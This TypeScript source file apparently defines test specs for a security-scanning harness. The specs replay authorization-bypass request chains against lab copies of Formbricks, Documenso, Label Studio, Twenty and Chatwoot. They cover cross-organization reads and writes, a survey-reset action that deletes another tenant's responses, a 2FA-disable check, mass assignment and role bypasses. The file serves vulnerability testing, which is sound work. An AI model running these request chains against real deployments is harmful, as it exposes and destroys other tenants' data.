/**
 * Oracle Upper-Bound farm specs split out of `upper-bound-cases.ts` (800-LOC cap): Formbricks, Documenso, Label Studio
 * cross-org object reads / writes, the extended Twenty specs, and the Chatwoot admin-only role boundary. Import through `upper-bound-cases.ts`
 * only: this module value-imports turn-script helpers from it, and no top-level statement here calls one (helpers run
 * only inside `turns`), so the cycle resolves while `upper-bound-cases.ts` is the entry point.
 *
 * Every route below is source-verified against the warm-farm trees (`<farmDir>/repos/<app>[-clean]`):
 *
 * - Label Studio 1.9.1 and 1.11.0 register every `all_permissions.*` rule as `rules.is_authenticated`, so object
 *   checks never compare organizations. Views without an org-filtered queryset therefore serve any org's objects on
 *   BOTH instances (vuln-only cases, no clean-twin claim); the org-filtered project list is the `0` FP control.
 * - Chatwoot v3.15.0 and v3.16.0 ship identical Pundit policies; `WebhookPolicy#index?` is administrator-only on
 *   both, so the admin-vs-agent boundary is a clean-only `0` FP control.
 */
import type { FarmFields, UpperBoundRuntime } from './upper-bound-cases.ts'
import { capture, citeExchanges, citeReproducer, send, seedValue } from './upper-bound-cases.ts'
import type { JsonRecord, SynthChainStep } from './synth-llm/types.ts'
import { mintThenOutsider } from './upper-bound-fixture.ts'

// ---------------------------------------------------------------------------------------------
// Formbricks 4.9.7 (org = tenant; management API authenticates ONLY via the persona's `x-api-key` header)
// ---------------------------------------------------------------------------------------------

const FB_V1 = '/api/v1/management'
const FB_V2 = '/api/v2/management'
const FB_KEY_HEADER = 'x-api-key'

/**
 * Victim discovery read: Formbricks 4.9.7 rejects `GET /api/v1/management/me` for an organization-scoped API key
 * (HTTP 400), while `GET /api/v2/me` answers it with the key's `environmentPermissions` (each carrying the
 * `environmentId` that scopes every management create), so it holds on a freshly reset org with zero surveys.
 */
const FB_ME = '/api/v2/me'
const fbVictimEnv = { path: FB_ME }
/** Victim `environmentId` captured from the step-`step` `/me` read (lazy: `capture` lives across the module cycle). */
const fbEnv = (step = 0): string => capture(step, 'data.environmentPermissions.0.environmentId')
/** The draft survey's one open-text question; a response's `data` is keyed by question id (ZSurveyQuestionId). */
const FB_QUESTION_ID = 'kovoUbNote'
/**
 * Benign survey create (`ZSurveyCreateInputWithEnvironmentId`: `questions` / `blocks` must not both be empty, so one
 * optional `openText` question with an i18n `headline`); `name` echoes in every survey read. A `draft` survey is the
 * neutral create recipe; the Server-Action reset differential seeds an `inProgress` survey so the management API can
 * attach a real response the destructive action then deletes.
 */
const fbCreateSurvey = (
  environmentId: string = fbEnv(),
  status: 'draft' | 'inProgress' = 'draft',
) => ({
  path: `${FB_V1}/surveys`,
  json: {
    environmentId,
    name: status === 'draft' ? 'kovo-ub-org-a-survey' : 'kovo-ub-org-a-live-survey',
    type: 'link',
    status,
    questions: [
      {
        id: FB_QUESTION_ID,
        type: 'openText',
        headline: { default: 'Kovo upper-bound org A question' },
        required: false,
      },
    ],
  },
})

/** `GET /api/v1/management/surveys` page size (`limit`); one survey keeps the list inside `bodyPreview`. */
const FB_ONE_SURVEY = Object.freeze({ limit: '1' })

export const FORMBRICKS_SECONDARY_FK: FarmFields = {
  app: 'formbricks',
  oracleFamily: 'tenancy_secondary_fk',
  protocol: 'rest',
  mode: 'A',
  credentialHeader: FB_KEY_HEADER,
  summary: 'Outsider-org key attaches a response to an org-A survey via a secondary foreign key',
  endpoints: [
    ['GET', `${FB_V1}/surveys`],
    ['POST', `${FB_V1}/surveys`],
    ['POST', `${FB_V1}/responses`],
  ],
  turns: rt => {
    const surveyId = capture(1, 'data.id')
    // `ZResponseInput` requires `environmentId` (cuid2); the outsider's key may write ONLY its own environment, so
    // the FK under test is `surveyId` alone (read the outsider's own env id). The victim survey is factory-seeded; the
    // free-text answer to its question is the writable string the host rotates into the mutation canary. Each env read
    // pages to ONE survey (`take: limit`, newest first): an unpaged org list overflows the 4 KiB `bodyPreview`, the
    // truncated JSON never parses, and the unresolved `environmentId` placeholder fails `hasPermission` (HTTP 401).
    return [
      send(rt.roles.victim, 'GET', `${FB_V1}/surveys`, { query: FB_ONE_SURVEY }),
      send(rt.roles.victim, 'POST', `${FB_V1}/surveys`, {
        json: fbCreateSurvey(capture(0, 'data.0.environmentId')).json,
        arm: 'setup',
      }),
      send(rt.roles.outsider, 'GET', `${FB_V1}/surveys`, { query: FB_ONE_SURVEY }),
      send(rt.roles.outsider, 'POST', `${FB_V1}/responses`, {
        json: {
          environmentId: capture(2, 'data.0.environmentId'),
          surveyId,
          finished: false,
          data: { [FB_QUESTION_ID]: 'kovo upper-bound org B answer' },
        },
      }),
      citeExchanges([3], 3, 'tenancy_secondary_fk', 'Cross-org survey reference accepted', {
        entitySlot: 'surveyId',
      }),
    ]
  },
}

export const FORMBRICKS_ACTION_CLASSES: FarmFields = {
  app: 'formbricks',
  oracleFamily: 'tenancy_canary',
  protocol: 'rest',
  mode: 'A',
  credentialHeader: FB_KEY_HEADER,
  summary: 'Outsider-org key reads an org-A environment action class by id',
  endpoints: [
    ['POST', `${FB_V1}/action-classes`],
    ['GET', `${FB_V1}/action-classes/:actionClassId`],
  ],
  turns: rt =>
    mintThenOutsider(rt, {
      prelude: [fbVictimEnv],
      create: {
        path: `${FB_V1}/action-classes`,
        json: {
          environmentId: fbEnv(),
          name: 'kovo-ub-org-a-action',
          type: 'code',
          key: 'kovo-ub-org-a-action',
          description: 'kovo-ub-org-a-action',
        },
      },
      idPath: 'data.id',
      probe: id => ({ path: `${FB_V1}/action-classes/${id}` }),
      title: 'Cross-org action class read',
    }),
}

export const FORMBRICKS_WEBHOOKS: FarmFields = {
  app: 'formbricks',
  oracleFamily: 'tenancy_canary',
  protocol: 'rest',
  mode: 'A',
  credentialHeader: FB_KEY_HEADER,
  summary: 'Outsider-org key reads an org-A webhook through the v2 management API',
  endpoints: [
    ['POST', `${FB_V2}/webhooks`],
    ['GET', `${FB_V2}/webhooks/:webhookId`],
  ],
  turns: rt =>
    mintThenOutsider(rt, {
      prelude: [fbVictimEnv],
      create: {
        path: `${FB_V2}/webhooks`,
        json: {
          environmentId: fbEnv(),
          name: 'kovo-ub-org-a-hook',
          url: 'https://example.com/kovo-ub-org-a-hook',
          source: 'user',
          triggers: ['responseCreated'],
          surveyIds: [],
        },
      },
      idPath: 'data.id',
      probe: id => ({ path: `${FB_V2}/webhooks/${id}` }),
      title: 'Cross-org webhook read (v2 management API)',
    }),
}

export const FORMBRICKS_BASELINE_READ: FarmFields = {
  app: 'formbricks',
  oracleFamily: 'tenancy_canary',
  protocol: 'rest',
  mode: 'A',
  credentialHeader: FB_KEY_HEADER,
  summary: 'Outsider-org key reads an org-A survey by id',
  endpoints: [
    ['POST', `${FB_V1}/surveys`],
    ['GET', `${FB_V1}/surveys/:surveyId`],
  ],
  turns: rt =>
    mintThenOutsider(rt, {
      prelude: [fbVictimEnv],
      create: fbCreateSurvey(),
      idPath: 'data.id',
      probe: id => ({ path: `${FB_V1}/surveys/${id}` }),
      title: 'Cross-org survey read',
    }),
}

/** Formbricks v1 management responses (victim-side seed + before/after state reads). */
const FB_RESPONSES = `${FB_V1}/responses`
/** `resetSurveyAction`'s environment-scoped Server Action route (`(analysis)/summary/page.tsx`). */
const FB_SURVEY_SUMMARY = '/environments/:environmentId/surveys/:surveyId/summary'

/** `http_send` with a raw body (a Next Server Action posts a JSON argument array, not a JSON-envelope object). */
function sendRaw(
  principalId: string,
  method: string,
  path: string,
  body: string,
  headers: Readonly<Record<string, string>>,
): SynthChainStep {
  const step = send(principalId, method, path, { headers })
  return { ...step, args: { ...step.args, body } }
}

/**
 * CVE-2026-110620 (CWE-639), live-verified on the pinned twins (`4.8.7` :13002 vs `4.9.7` :13052):
 * `resetSurveyAction` (`(analysis)/summary/actions.ts`, `authenticatedActionClient`) resets a survey by deleting its
 * responses. 4.8.7 authorizes the caller-supplied `organizationId` / `projectId` and then deletes responses for the
 * supplied `surveyId` with no tenant filter, so an org-B owner resetting an org-A survey id succeeds
 * (`200 success:true`); 4.9.7 derives both ids from the survey and the same org-B session fails authorization
 * (`200 success:false serverError`) — the clean twin's `0` FP bar.
 *
 * Personas are next-auth session cookies (no `credentialHeader`; the persona's `x-api-key` extra header still
 * authenticates the management reads/seeds). The Server Action id is build-generated — 4.8.7 and 4.9.7 ship different
 * `server-reference-manifest.json` ids — so it is resolved from the target's harvested manifest via the farm seed
 * (`next_actions.resetSurveyAction`), never baked in. Unseeded, the header is omitted and the call fails closed. The
 * outsider's own `organizationId` / `projectId` / `environmentId` are read from its `/api/v2/me` (both builds expose
 * them), so the same turn script runs unchanged on `4.8.7` and `4.9.7`.
 *
 * Trace shape: victimBefore response list -> outsider `resetSurveyAction` -> victimAfter response list (the live
 * state-deletion differential). The action is transported as a POST but is semantically a destructive mutation, so the
 * kernel's write lane still owns the verdict (a POST-shaped read/mutation is never claimed as a read).
 */
export const FORMBRICKS_RESET_SURVEY: FarmFields = {
  app: 'formbricks',
  oracleFamily: 'tenancy_canary',
  protocol: 'next-action',
  mode: 'A',
  summary: 'Outsider resets an org-A survey through resetSurveyAction (CVE-2026-110620, CWE-639)',
  endpoints: [
    ['GET', FB_ME],
    ['POST', `${FB_V1}/surveys`],
    ['POST', FB_RESPONSES],
    ['GET', FB_RESPONSES],
    ['POST', FB_SURVEY_SUMMARY],
  ],
  turns: rt => {
    const actionId = seedValue(rt, 'next_actions.resetSurveyAction', '')
    const victimEnv = fbEnv(0)
    const victimSurvey = capture(1, 'data.id')
    const victimResponses = () =>
      send(rt.roles.victim, 'GET', FB_RESPONSES, {
        query: { surveyId: victimSurvey, limit: '1' },
      })
    return [
      send(rt.roles.victim, 'GET', fbVictimEnv.path),
      send(rt.roles.victim, 'POST', `${FB_V1}/surveys`, {
        json: fbCreateSurvey(victimEnv, 'inProgress').json,
        arm: 'setup',
      }),
      // Victim seed: one real response, so the reset is a state deletion with a before/after differential.
      send(rt.roles.victim, 'POST', FB_RESPONSES, {
        json: {
          environmentId: victimEnv,
          surveyId: victimSurvey,
          finished: false,
          data: { [FB_QUESTION_ID]: 'kovo upper-bound org A answer' },
        },
        arm: 'setup',
      }),
      victimResponses(),
      // The outsider's own tenant ids: 4.8.7 authorizes against these caller-supplied values, 4.9.7 derives them
      // from the victim survey id (so the same org-B session is refused before the delete).
      send(rt.roles.outsider, 'GET', fbVictimEnv.path),
      sendRaw(
        rt.roles.outsider,
        'POST',
        `/environments/${capture(4, 'data.environmentPermissions.0.environmentId')}/surveys/${victimSurvey}/summary`,
        JSON.stringify([
          {
            surveyId: victimSurvey,
            organizationId: capture(4, 'data.organizationId'),
            projectId: capture(4, 'data.environmentPermissions.0.projectId'),
          },
        ]),
        {
          accept: 'text/x-component',
          'content-type': 'text/plain;charset=UTF-8',
          ...(actionId ? { 'next-action': actionId } : {}),
        },
      ),
      victimResponses(),
      citeExchanges(
        [0, 1, 2, 3, 5, 6],
        5,
        'tenancy_canary',
        'Cross-environment survey reset via server action (victim responses deleted)',
        { entitySlot: 'surveyId' },
      ),
    ]
  },
}

// ---------------------------------------------------------------------------------------------
// Documenso v2.22 (personal organisation + team per user; session cookie; tRPC JSON envelopes; non-GET needs Origin)
// ---------------------------------------------------------------------------------------------

const TRPC = '/api/trpc'
/** Documenso's CSRF middleware requires `Origin` == the app origin on every non-GET tRPC / auth call. */
const SAME_ORIGIN = Object.freeze({ origin: '<origin:0>' })
const trpcInput = (json: JsonRecord): Readonly<Record<string, string>> => ({
  input: JSON.stringify({ json }),
})
/**
 * Team-scoped procedures read `ctx.teamId` from `x-team-id` (missing -> `-1` -> team lookup fails, HTTP 400/404).
 * Step `step` must be the persona's `organisation.internal.getOrganisationSession` read (its orgs + teams).
 */
const DOCUMENSO_SESSION = `${TRPC}/organisation.internal.getOrganisationSession`
const documensoTeam = (step: number): Readonly<Record<string, string>> => ({
  'x-team-id': capture(step, 'result.data.json.0.teams.0.id'),
})

export const DOCUMENSO_FOLDER_READ: FarmFields = {
  app: 'documenso',
  oracleFamily: 'tenancy_canary',
  protocol: 'trpc',
  mode: 'A',
  summary: 'Outsider lists an org-A folder (breadcrumbs echo it) through a tRPC query',
  endpoints: [
    ['GET', DOCUMENSO_SESSION],
    ['POST', `${TRPC}/folder.createFolder`],
    ['GET', `${TRPC}/folder.getFolders`],
  ],
  turns: rt => {
    // `getFolders` -> `{ folders, breadcrumbs, type }`; with `parentId`, `breadcrumbs[0]` is the parent folder itself.
    const team = documensoTeam(0)
    return mintThenOutsider(rt, {
      prelude: [{ path: DOCUMENSO_SESSION }],
      create: {
        path: `${TRPC}/folder.createFolder`,
        json: { json: { name: 'kovo-ub-org-a-folder', type: 'DOCUMENT' } },
        headers: { ...team, ...SAME_ORIGIN },
      },
      idPath: 'result.data.json.id',
      probe: id => ({
        path: `${TRPC}/folder.getFolders`,
        query: trpcInput({ parentId: id, type: 'DOCUMENT' }),
        headers: team,
      }),
      title: 'Cross-organisation folder read via tRPC',
    })
  },
}

/** `templateId` is `z.number()`: splice the captured id into the tRPC envelope unquoted. */
const templateIdInput = (id: string): string => `{"json":{"templateId":${id}}}`

export const DOCUMENSO_TEMPLATE_READ: FarmFields = {
  app: 'documenso',
  oracleFamily: 'tenancy_canary',
  protocol: 'trpc',
  mode: 'A',
  summary: 'Outsider reads an org-A template by id through a tRPC query',
  endpoints: [
    ['GET', DOCUMENSO_SESSION],
    ['GET', `${TRPC}/template.findTemplates`],
    ['POST', `${TRPC}/template.duplicateTemplate`],
    ['GET', `${TRPC}/template.getTemplateById`],
  ],
  turns: rt => {
    const team = documensoTeam(0)
    // A template create needs an uploaded file, so the victim mints a fresh template by duplicating one of its own
    // (JSON-only `duplicateTemplate`): a real Mode-1 victim seed whose new integer PK every witness round re-mints.
    return mintThenOutsider(rt, {
      prelude: [
        { path: DOCUMENSO_SESSION },
        {
          path: `${TRPC}/template.findTemplates`,
          query: trpcInput({ page: 1, perPage: 10 }),
          headers: team,
        },
      ],
      create: {
        path: `${TRPC}/template.duplicateTemplate`,
        rawJson: templateIdInput(capture(1, 'result.data.json.data.0.id')),
        headers: { ...team, ...SAME_ORIGIN },
      },
      idPath: 'result.data.json.id',
      probe: id => ({
        path: `${TRPC}/template.getTemplateById`,
        query: { input: templateIdInput(id) },
        headers: team,
      }),
      title: 'Cross-organisation template read via tRPC',
    })
  },
}

/**
 * 2FA disable is the Hono auth route `POST /api/auth/two-factor/disable` (no tRPC procedure); it validates
 * `{ totpCode?, backupCode? }`, then requires a session, then rejects an all-empty factor. A non-empty placeholder code
 * reaches the factor check; `GET /api/auth/session` reads the factor state back (`user.twoFactorEnabled`).
 */
const DOCUMENSO_AUTH_SESSION = '/api/auth/session'
const DOCUMENSO_2FA_DISABLE = '/api/auth/two-factor/disable'

export const DOCUMENSO_STEP_UP: FarmFields = {
  app: 'documenso',
  oracleFamily: 'step_up_bypass',
  protocol: 'rest',
  mode: 'A',
  summary: 'Account second-factor change accepted without the factor check',
  endpoints: [
    ['GET', DOCUMENSO_AUTH_SESSION],
    ['POST', DOCUMENSO_2FA_DISABLE],
  ],
  turns: rt => [
    send(rt.roles.victim, 'GET', DOCUMENSO_AUTH_SESSION), // factor-state readback (step-up auto-resolves it)
    send(rt.roles.victim, 'POST', DOCUMENSO_2FA_DISABLE, {
      json: { totpCode: '000000' },
      headers: SAME_ORIGIN, // `/api/auth/*` CSRF middleware: Origin must be the app origin
    }),
    citeExchanges([0, 1], 1, 'step_up_bypass', 'Second-factor change without factor proof', {
      factorField: 'totpCode',
      statePath: 'user.twoFactorEnabled',
    }),
  ],
}

// ---------------------------------------------------------------------------------------------
// Label Studio 1.9.1 / 1.11.0 (organization = tenant; DRF `Authorization: Token` header personas)
// ---------------------------------------------------------------------------------------------

/** Seeded org-A project id (`seed_objects.org-a.project_id`, else `private_seed_object.id`, else `1`). */
function lsProjectId(rt: UpperBoundRuntime): string {
  return seedValue(
    rt,
    'seed_objects.org-a.project_id',
    seedValue(rt, 'private_seed_object.id', '1'),
  )
}

const LS_PROJECTS = '/api/projects/'
/** Benign org-A project create (`ProjectListAPI.perform_create`; the `title` echoes in every project read). */
const lsCreateProject = { path: LS_PROJECTS, json: { title: 'kovo-ub-org-a-project' } }
/**
 * Benign org-A task create in the victim's seeded project (`TaskListAPI`: integer `project` pk; space-bearing free
 * text in `data.text`, which echoes in every task read).
 */
const lsCreateTask = (rt: UpperBoundRuntime) => ({
  path: '/api/tasks/',
  json: { data: { text: 'kovo upper-bound org A task' }, project: Number(lsProjectId(rt)) },
})

/** `GET /api/dm/project/?project=<id>` (`data_manager/api.py` `ProjectStateAPI`: unfiltered `get_object_or_404`). */
export function labelStudioDmProjectRead(): FarmFields {
  return {
    app: 'label-studio',
    oracleFamily: 'tenancy_canary',
    protocol: 'rest',
    mode: 'A',
    summary:
      'Outsider-organization user reads the org-A project state through the data-manager API',
    endpoints: [
      ['POST', LS_PROJECTS],
      ['GET', '/api/dm/project/'],
    ],
    turns: rt =>
      mintThenOutsider(rt, {
        create: lsCreateProject,
        idPath: 'id',
        probe: id => ({ path: '/api/dm/project/', query: { project: id } }),
        title: 'Outsider-organization read of a victim project via the data-manager state API',
      }),
  }
}

/** `GET /api/tasks/<id>/` (`tasks/api.py` `TaskAPI.get_queryset`: `get_object_or_404(Task, pk=...)`, no org filter). */
export function labelStudioTaskDetailRead(): FarmFields {
  return {
    app: 'label-studio',
    oracleFamily: 'tenancy_canary',
    protocol: 'rest',
    mode: 'A',
    summary: 'Outsider-organization user reads an org-A task detail',
    endpoints: [
      ['POST', '/api/tasks/'],
      ['GET', '/api/tasks/:id/'],
    ],
    turns: rt =>
      mintThenOutsider(rt, {
        create: lsCreateTask(rt),
        idPath: 'id',
        probe: id => ({ path: `/api/tasks/${id}/` }),
        title: 'Outsider-organization read of a victim task',
      }),
  }
}

/** `GET /api/projects/<id>/sample-task/` (`projects/api.py` `ProjectSampleTask`: `queryset = Project.objects.all()`). */
export function labelStudioSampleTaskRead(): FarmFields {
  return {
    app: 'label-studio',
    oracleFamily: 'tenancy_canary',
    protocol: 'rest',
    mode: 'A',
    summary:
      'Outsider-organization user reads the org-A project through the sample-task retrieve view',
    endpoints: [
      ['POST', LS_PROJECTS],
      ['GET', '/api/projects/:id/sample-task/'],
    ],
    turns: rt =>
      mintThenOutsider(rt, {
        create: lsCreateProject,
        idPath: 'id',
        probe: id => ({ path: `${LS_PROJECTS}${id}/sample-task/` }),
        title: 'Outsider-organization read of a victim project via the sample-task view',
      }),
  }
}

/**
 * `POST /api/tasks/<id>/annotations/` (`tasks/api.py` `AnnotationsListAPI`: `parent_queryset = Task.objects.all()`, so
 * `perform_create` attaches to any org's task). Victim task create, outsider write (probe), victim readback of the task
 * detail (`TaskAPI` / `DataManagerTaskSerializer` echoes both `data.text` and the expanded `annotations`), so the
 * readback shows the outsider-authored annotation on the victim's own object (the host adds the anon control itself).
 */
export function labelStudioTaskAnnotationWrite(): FarmFields {
  const annotations = (id: string) => `/api/tasks/${id}/annotations/`
  return {
    app: 'label-studio',
    oracleFamily: 'tenancy_canary',
    protocol: 'rest',
    mode: 'A',
    summary: 'Outsider-organization user attaches an annotation to an org-A task',
    endpoints: [
      ['POST', '/api/tasks/'],
      ['GET', '/api/tasks/:id/'],
      ['POST', '/api/tasks/:id/annotations/'],
    ],
    turns: rt =>
      mintThenOutsider(rt, {
        create: lsCreateTask(rt),
        idPath: 'id',
        probe: id => ({
          method: 'POST',
          path: annotations(id),
          // A benign textarea value: the attacker-side mutation slot the victim readback echoes.
          json: {
            result: [
              {
                from_name: 'kovo',
                to_name: 'kovo',
                type: 'textarea',
                value: { text: ['kovo upper-bound org B note'] },
              },
            ],
            lead_time: 1,
          },
        }),
        readback: id => ({ path: `/api/tasks/${id}/` }),
        title: 'Outsider-organization annotation write on a victim task (victim readback)',
      }),
  }
}

/** `GET /api/projects/` (`ProjectListAPI.get_queryset` filters by `active_organization` on both instances). */
export function labelStudioProjectListControl(): FarmFields {
  return {
    app: 'label-studio',
    oracleFamily: 'tenancy_canary',
    protocol: 'rest',
    mode: 'A',
    summary:
      'Org-scoped project list: the outsider organization never sees an org-A project (0 FP control)',
    endpoints: [
      ['POST', LS_PROJECTS],
      ['GET', LS_PROJECTS],
    ],
    turns: rt =>
      mintThenOutsider(rt, {
        create: lsCreateProject,
        idPath: 'id',
        probe: () => ({ path: LS_PROJECTS }),
        // A list probe has no object id slot: the cited create seeds each round and the kernel judges canary absence.
        citeCreate: true,
        title: 'Outsider-organization project list exposes a victim project',
      }),
  }
}

// ---------------------------------------------------------------------------------------------
// Twenty v2.66 extended specs (workspace = tenant; bearer personas; auth/workspace resolvers on /metadata)
// ---------------------------------------------------------------------------------------------

export const TWENTY_GQL = '/graphql'
export const TWENTY_METADATA = '/metadata'

/**
 * The member self-service settings write (`/metadata` `updateWorkspaceMemberSettings`: self-updates need no flag,
 * while `/graphql` `updateWorkspaceMember` needs `WORKSPACE_MEMBERS`). Its deny-by-default key allowlist keeps the
 * server-owned `userEmail` out; the free-text `jobTitle` is the benign twin field. Readback: the member record.
 */
const TWENTY_MEMBER_ID = '{{step0.data.currentUser.workspaceMember.id}}'
const TWENTY_CURRENT_MEMBER = { query: 'query { currentUser { workspaceMember { id } } }' }
const TWENTY_MEMBER_SETTINGS =
  'mutation U($id: UUID!, $u: JSON!) { updateWorkspaceMemberSettings(input: { workspaceMemberId: $id, update: $u }) }'
const TWENTY_MEMBER_TITLE = 'Kovo UB member title'
export const TWENTY_MASS_ASSIGN: FarmFields = {
  app: 'twenty',
  oracleFamily: 'mass_assignment',
  protocol: 'graphql',
  mode: 'C',
  summary: 'Member self-service settings update persists a server-owned workspace member field',
  endpoints: [
    ['POST', TWENTY_METADATA],
    ['POST', TWENTY_GQL],
  ],
  turns: rt => {
    const actor = rt.roles.peer ?? rt.roles.outsider
    // A prior benign same-operation write (the twin field alone): the host's before-readback then already holds that
    // `jobTitle`, so the pre-existing filter leaves exactly `userEmail` as the restricted leaf (never the benign twin),
    // and the stripped control write still carries a valid `jobTitle`.
    return [
      send(actor, 'POST', TWENTY_METADATA, { json: TWENTY_CURRENT_MEMBER }),
      send(actor, 'POST', TWENTY_METADATA, {
        json: {
          query: TWENTY_MEMBER_SETTINGS,
          variables: {
            id: capture(0, 'data.currentUser.workspaceMember.id'),
            u: { jobTitle: TWENTY_MEMBER_TITLE },
          },
        },
      }),
      citeReproducer(
        [
          {
            principalId: actor,
            method: 'POST',
            path: TWENTY_METADATA,
            json: TWENTY_CURRENT_MEMBER,
          },
          {
            principalId: actor,
            method: 'POST',
            path: TWENTY_METADATA,
            json: {
              query: TWENTY_MEMBER_SETTINGS,
              variables: {
                id: TWENTY_MEMBER_ID,
                u: { jobTitle: TWENTY_MEMBER_TITLE, userEmail: 'kovo-ub-member@example.com' },
              },
            },
          },
          {
            principalId: actor,
            method: 'POST',
            path: TWENTY_GQL,
            json: {
              query:
                'query R($id: UUID!) { workspaceMember(filter: { id: { eq: $id } }) { id jobTitle userEmail } }',
              variables: { id: TWENTY_MEMBER_ID },
            },
          },
        ],
        'mass_assignment',
        'Server-owned member field accepted on a self-service settings update',
      ),
    ]
  },
}

export const TWENTY_FIELD_SCOPE: FarmFields = {
  app: 'twenty',
  oracleFamily: 'field_scope_rls',
  protocol: 'graphql',
  mode: 'A',
  summary: 'Restricted field readable through an alternate GraphQL selection',
  endpoints: [['POST', TWENTY_GQL]],
  turns: rt => {
    const jobTitle = 'Kovo UB Restricted Lead'
    const reader = rt.roles.peer ?? rt.roles.outsider
    return [
      send(rt.roles.victim, 'POST', TWENTY_GQL, {
        json: {
          query: 'mutation P($d: PersonCreateInput!) { createPerson(data: $d) { id jobTitle } }',
          variables: { d: { name: { firstName: 'Kovo', lastName: 'Upper Bound' }, jobTitle } },
        },
        arm: 'setup',
      }),
      send(rt.roles.victim, 'POST', TWENTY_GQL, {
        json: {
          query: 'query R($id: UUID!) { person(filter: { id: { eq: $id } }) { id jobTitle } }',
          variables: { id: capture(0, 'data.createPerson.id') },
        },
      }),
      // Uncited discovery read: `search` returns `recordId` / `label` only (never `id` / `jobTitle`) and its static
      // `q` is never rebound to the host canary, so it cannot witness the field.
      send(reader, 'POST', TWENTY_GQL, {
        json: {
          query:
            'query S($q: String!) { search(searchInput: $q, limit: 10) ' +
            '{ edges { node { recordId objectNameSingular label } } } }',
          variables: { q: jobTitle },
        },
      }),
      // Witness: an id-bound alternate root selection. The canary rides only the mint, so no probe echoes it.
      send(reader, 'POST', TWENTY_GQL, {
        json: {
          query:
            'query A($id: UUID!) { people(filter: { id: { eq: $id } }) ' +
            '{ edges { node { id jobTitle } } } }',
          variables: { id: capture(0, 'data.createPerson.id') },
        },
      }),
      citeExchanges(
        [0, 1, 3],
        3,
        'field_scope_rls',
        'Restricted field visible via alternate read path',
        {
          fieldPath: 'jobTitle',
        },
      ),
    ]
  },
}

export const TWENTY_RBAC: FarmFields = {
  app: 'twenty',
  oracleFamily: 'intra_tenant_rbac_bfla',
  protocol: 'graphql',
  mode: 'A',
  summary: 'Member invokes an admin-only workspace mutation',
  endpoints: [['POST', TWENTY_METADATA]],
  // `updateWorkspace` gates `displayName` per field (`WORKSPACE` flag); no AST sibling guard to cite, so the host
  // auto-resolves the role premise (no `handlerRef` / `siblingRef`).
  // Kernel order: owner control (byte-identical GraphQL body, 2xx) < before-read < member probe < after-read. A
  // post-probe owner replay fails `invalid_privileged_control`; the owner reset restores the baseline name first.
  turns: rt => {
    const { victim } = rt.roles
    const actor = rt.roles.peer ?? rt.roles.outsider
    const read = { query: 'query { currentWorkspace { id displayName } }' }
    const mutation =
      'mutation W($d: UpdateWorkspaceInput!) { updateWorkspace(data: $d) { id displayName } }'
    const renameTo = (displayName: string) => ({
      query: mutation,
      variables: { d: { displayName } },
    })
    const rename = renameTo('Kovo UB Renamed Workspace')
    return [
      send(victim, 'POST', TWENTY_METADATA, { json: read, arm: 'setup' }),
      // The owner's allowed rename IS the privileged control (identical body to the probe).
      send(victim, 'POST', TWENTY_METADATA, { json: rename, arm: 'control' }),
      send(victim, 'POST', TWENTY_METADATA, {
        json: renameTo(capture(0, 'data.currentWorkspace.displayName')),
        arm: 'setup',
      }),
      send(victim, 'POST', TWENTY_METADATA, { json: read, arm: 'setup' }),
      send(actor, 'POST', TWENTY_METADATA, { json: rename }),
      send(victim, 'POST', TWENTY_METADATA, { json: read, arm: 'control' }),
      citeExchanges(
        [0, 1, 2, 3, 4, 5],
        4,
        'intra_tenant_rbac_bfla',
        'Member renames the workspace',
      ),
    ]
  },
}

// ---------------------------------------------------------------------------------------------
// Chatwoot v3.15.0 / v3.16.0 (account = tenant; `api_access_token` header personas; Pundit roles)
// ---------------------------------------------------------------------------------------------

/**
 * `GET /api/v1/accounts/<id>/webhooks` (`WebhooksController` `check_authorization` -> `WebhookPolicy#index?` =
 * `administrator?`): the administrator's list is the allowed baseline, the same-account agent repeats it.
 */
export function chatwootWebhooksAdminRbac(): FarmFields {
  return {
    app: 'chatwoot',
    oracleFamily: 'intra_tenant_rbac_bfla',
    protocol: 'rest',
    mode: 'A',
    summary: 'Same-account agent reads the administrator-only webhook list (Pundit role boundary)',
    endpoints: [
      ['GET', '/api/v1/accounts/:accountId'],
      ['GET', '/api/v1/accounts/:accountId/webhooks'],
    ],
    turns: rt => {
      const { victim } = rt.roles
      const account = seedValue(rt, 'org_a_owner.account_id', '1')
      const webhooks = `/api/v1/accounts/${account}/webhooks`
      return [
        // The administrator's allowed list read IS the privileged control (never a victim seed).
        send(victim, 'GET', webhooks, { arm: 'control' }),
        send(rt.roles.peer ?? rt.roles.outsider, 'GET', webhooks),
        citeExchanges(
          [0, 1],
          1,
          'intra_tenant_rbac_bfla',
          'Same-account agent reads the administrator-only webhook list',
        ),
      ]
    },
  }
}
